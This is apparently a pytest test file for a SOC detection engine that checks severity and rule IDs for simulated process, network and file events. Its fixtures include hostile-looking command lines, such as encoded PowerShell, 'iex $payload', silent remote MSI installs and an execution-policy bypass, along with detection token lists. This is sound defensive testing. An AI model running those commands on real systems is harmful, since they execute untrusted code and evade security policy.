from __future__ import annotations

from soc_monitor.detection import DetectionEngine
from soc_monitor.models import EventCategory, Observation, Severity


def test_benign_browser_process_is_informational(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        Observation(
            category=EventCategory.PROCESS,
            event_type="process.created",
            title="New process",
            message="New process: chrome.exe",
            attributes={
                "name": "chrome.exe",
                "executable": "C:/Program Files/Google/Chrome/Application/chrome.exe",
                "command_line": "chrome.exe",
                "parent_name": "explorer.exe",
            },
            fingerprint_hint="process:100:1",
        )
    )

    assert event is not None
    assert event.severity is Severity.INFO
    assert event.rule_id == "PROC-001"


def test_encoded_powershell_from_temp_is_high_risk(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        Observation(
            category=EventCategory.PROCESS,
            event_type="process.created",
            title="New process",
            message="PowerShell launched",
            attributes={
                "name": "powershell.exe",
                "executable": "C:/Users/Test/AppData/Local/Temp/powershell.exe",
                "command_line": "powershell.exe -EncodedCommand AAAA",
                "parent_name": "winword.exe",
            },
            fingerprint_hint="process:101:1",
        )
    )

    assert event is not None
    assert event.severity is Severity.CRITICAL
    assert event.risk_score == 100
    assert event.rule_id == "PROC-OFFICE-CHILD"


def test_loopback_network_connection_is_not_a_warning(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        Observation(
            category=EventCategory.NETWORK,
            event_type="network.connection",
            title="Connection",
            message="Local connection",
            attributes={
                "remote_ip": "127.0.0.1",
                "remote_port": 5985,
                "process_name": "python.exe",
            },
            fingerprint_hint="network:local",
        )
    )

    assert event is not None
    assert event.severity is Severity.INFO
    assert event.risk_score == 0
    assert event.rule_id == "NET-LOOPBACK"


def test_blocklisted_destination_is_critical(config_factory) -> None:
    config = config_factory(
        collectors={
            "process": {"enabled": True, "interval_seconds": 1},
            "network": {
                "enabled": True,
                "interval_seconds": 1,
                "suspicious_ports": [445, 4444],
                "common_ports": [53, 80, 443],
                "allowlisted_destinations": [],
                "blocklisted_destinations": ["203.0.113.7"],
            },
            "filesystem": {
                "enabled": False,
                "interval_seconds": 1,
                "paths": [],
            },
        }
    )
    engine = DetectionEngine(config)
    event = engine.evaluate(
        Observation(
            category=EventCategory.NETWORK,
            event_type="network.connection",
            title="Connection",
            message="Blocked destination",
            attributes={
                "remote_ip": "203.0.113.7",
                "remote_port": 443,
                "process_name": "chrome.exe",
            },
            fingerprint_hint="network:blocklisted",
        )
    )

    assert event is not None
    assert event.severity is Severity.CRITICAL
    assert event.rule_id == "NET-BLOCKLIST"


def test_suspicious_port_is_medium(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        Observation(
            category=EventCategory.NETWORK,
            event_type="network.connection",
            title="Connection",
            message="Risky connection",
            attributes={
                "remote_ip": "8.8.8.8",
                "remote_port": 4444,
                "process_name": "example.exe",
            },
            fingerprint_hint="network:risky-port",
        )
    )

    assert event is not None
    assert event.severity is Severity.MEDIUM
    assert event.rule_id == "NET-RISKY-PORT"


def test_startup_script_creation_is_critical(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        Observation(
            category=EventCategory.FILESYSTEM,
            event_type="file.created",
            title="File created",
            message="Startup script created",
            attributes={
                "path": "C:/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup/run.ps1"
            },
            fingerprint_hint="file:startup",
        )
    )

    assert event is not None
    assert event.severity is Severity.CRITICAL
    assert event.rule_id == "FILE-STARTUP"


def test_duplicate_observations_are_suppressed(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    observation = Observation(
        category=EventCategory.NETWORK,
        event_type="network.connection",
        title="Connection",
        message="Repeated connection",
        attributes={"remote_ip": "8.8.8.8", "remote_port": 443, "process_name": "chrome.exe"},
        fingerprint_hint="network:duplicate",
    )

    first = engine.evaluate(observation)
    second = engine.evaluate(observation)

    assert first is not None
    assert second is None


def test_system_lifecycle_events_are_not_deduplicated(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    observation = Observation(
        category=EventCategory.SYSTEM,
        event_type="application.started",
        title="Started",
        message="Started",
        fingerprint_hint="application:started",
    )

    assert engine.evaluate(observation) is not None
    assert engine.evaluate(observation) is not None


def _process_observation(*, fingerprint: str, **attributes: object) -> Observation:
    return Observation(
        category=EventCategory.PROCESS,
        event_type="process.created",
        title="New process",
        message=f"New process: {attributes.get('name', 'unknown')}",
        attributes=attributes,
        fingerprint_hint=fingerprint,
    )


def test_msiexec_embedding_events_are_informational_and_do_not_match_iex(config_factory) -> None:
    engine = DetectionEngine(
        config_factory(
            detection={
                "minimum_persisted_severity": "INFO",
                "minimum_alert_severity": "MEDIUM",
                "deduplication_window_seconds": 60,
                "suspicious_process_names": ["powershell.exe", "pwsh.exe", "cmd.exe"],
                "suspicious_command_tokens": [" iex ", "invoke-expression"],
                "office_process_names": ["winword.exe", "excel.exe"],
            }
        )
    )
    events = [
        engine.evaluate(
            _process_observation(
                fingerprint="process:16232:1783691273.3130393",
                name="msiexec.exe",
                executable=r"C:\Windows\SysWOW64\msiexec.exe",
                command_line=(
                    r"C:\Windows\syswow64\MsiExec.exe "
                    r"-Embedding 2D9D525DA5B7F0454B3C0613EF56CC4F"
                ),
                parent_name="msiexec.exe",
                parent_pid=9616,
                pid=16232,
            )
        ),
        engine.evaluate(
            _process_observation(
                fingerprint="process:14140:1783691507.2338018",
                name="msiexec.exe",
                executable=r"C:\Windows\SysWOW64\msiexec.exe",
                command_line=(
                    r"C:\Windows\syswow64\MsiExec.exe "
                    r"-Embedding FCD42C87B889383AA39381FB6B8CCA96"
                ),
                parent_name="msiexec.exe",
                parent_pid=9616,
                pid=14140,
            )
        ),
    ]

    assert all(event is not None for event in events)
    for event in events:
        assert event is not None
        assert event.severity is Severity.INFO
        assert event.risk_score == 5
        assert event.rule_id == "PROC-MSI-EMBEDDING"
        assert "Trusted Windows Installer COM worker pattern" in event.attributes["reasons"]
        assert not any("iex" in reason.casefold() for reason in event.attributes["reasons"])


def test_powershell_iex_alias_is_detected_with_executable_scope(config_factory) -> None:
    engine = DetectionEngine(
        config_factory(
            detection={
                "minimum_persisted_severity": "INFO",
                "minimum_alert_severity": "MEDIUM",
                "deduplication_window_seconds": 60,
                "suspicious_process_names": ["powershell.exe", "pwsh.exe", "cmd.exe"],
                "suspicious_command_tokens": [" iex "],
                "office_process_names": ["winword.exe", "excel.exe"],
            }
        )
    )
    event = engine.evaluate(
        _process_observation(
            fingerprint="process:powershell:iex",
            name="powershell.exe",
            executable=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line='powershell.exe -NoProfile -Command "iex $payload"',
            parent_name="explorer.exe",
        )
    )

    assert event is not None
    assert event.severity is Severity.MEDIUM
    assert event.risk_score == 50
    assert event.rule_id == "PROC-PS-INVOKE-EXPRESSION"
    assert any("Invoke-Expression alias" in reason for reason in event.attributes["reasons"])


def test_iex_boundary_does_not_match_inside_another_word(config_factory) -> None:
    engine = DetectionEngine(
        config_factory(
            detection={
                "minimum_persisted_severity": "INFO",
                "minimum_alert_severity": "MEDIUM",
                "deduplication_window_seconds": 60,
                "suspicious_process_names": ["powershell.exe"],
                "suspicious_command_tokens": ["iex"],
                "office_process_names": [],
            }
        )
    )
    event = engine.evaluate(
        _process_observation(
            fingerprint="process:powershell:not-iex",
            name="powershell.exe",
            executable=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -Command Write-Output msiexec.exe",
            parent_name="explorer.exe",
        )
    )

    assert event is not None
    assert event.severity is Severity.LOW
    assert event.risk_score == 20
    assert event.rule_id == "PROC-LOLBIN"
    assert not any("matched" in reason.casefold() for reason in event.attributes["reasons"])


def test_msiexec_from_untrusted_path_is_critical(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        _process_observation(
            fingerprint="process:fake-msiexec",
            name="msiexec.exe",
            executable=r"C:\Users\Test\AppData\Local\Temp\msiexec.exe",
            command_line=r"msiexec.exe /i C:\Users\Test\Downloads\payload.msi /qn",
            parent_name="powershell.exe",
        )
    )

    assert event is not None
    assert event.severity is Severity.CRITICAL
    assert event.risk_score == 100
    assert event.rule_id == "PROC-MSI-MASQUERADE"
    assert any("unexpected path" in reason for reason in event.attributes["reasons"])


def test_trusted_msiexec_remote_package_is_medium_risk(config_factory) -> None:
    engine = DetectionEngine(config_factory())
    event = engine.evaluate(
        _process_observation(
            fingerprint="process:remote-msi",
            name="msiexec.exe",
            executable=r"C:\Windows\System32\msiexec.exe",
            command_line="msiexec.exe /i https://example.invalid/package.msi /qn",
            parent_name="explorer.exe",
        )
    )

    assert event is not None
    assert event.severity is Severity.MEDIUM
    assert event.risk_score == 50
    assert event.rule_id == "PROC-MSI-REMOTE-PACKAGE"


def test_powershell_policy_bypass_matches_switch_form(config_factory) -> None:
    engine = DetectionEngine(
        config_factory(
            detection={
                "minimum_persisted_severity": "INFO",
                "minimum_alert_severity": "MEDIUM",
                "deduplication_window_seconds": 60,
                "suspicious_process_names": ["powershell.exe"],
                "suspicious_command_tokens": ["executionpolicy bypass"],
                "office_process_names": [],
            }
        )
    )
    event = engine.evaluate(
        _process_observation(
            fingerprint="process:powershell:policy-bypass",
            name="powershell.exe",
            executable=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -ExecutionPolicy Bypass -File script.ps1",
            parent_name="explorer.exe",
        )
    )

    assert event is not None
    assert event.severity is Severity.MEDIUM
    assert event.risk_score == 45
    assert event.rule_id == "PROC-PS-POLICY-BYPASS"
